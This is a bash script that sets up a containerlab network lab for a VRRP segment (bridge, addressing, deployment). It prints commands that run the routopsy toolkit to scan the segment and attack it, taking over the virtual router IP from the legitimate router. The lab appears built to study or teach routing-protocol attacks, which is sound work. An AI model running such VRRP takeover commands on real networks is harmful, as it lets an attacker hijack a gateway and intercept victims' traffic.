#!/usr/bin/env bash
# Create the host bridge for the segment, put the attacker (host) on it, deploy.
set -euo pipefail
BRIDGE=clabvrrp
cd "$(dirname "$0")"
ip link show "$BRIDGE" >/dev/null 2>&1 || sudo ip link add "$BRIDGE" type bridge
sudo ip link set "$BRIDGE" up
sudo ip addr replace 10.70.70.254/24 dev "$BRIDGE"
sudo containerlab deploy -t vrrp.clab.yml
cat <<MSG

Lab up. Legitimate vrrp owns VIP 10.70.70.100; victim defaults through it. Attack from the
host (from routopsy-toolkit/):

  sudo .venv/bin/python main.py --interface clabvrrp --protocol vrrp --scan --count 5
  sudo .venv/bin/python main.py --interface clabvrrp --protocol vrrp --attack --target 10.70.70.2 --count 5

Tear down: ./destroy.sh
MSG
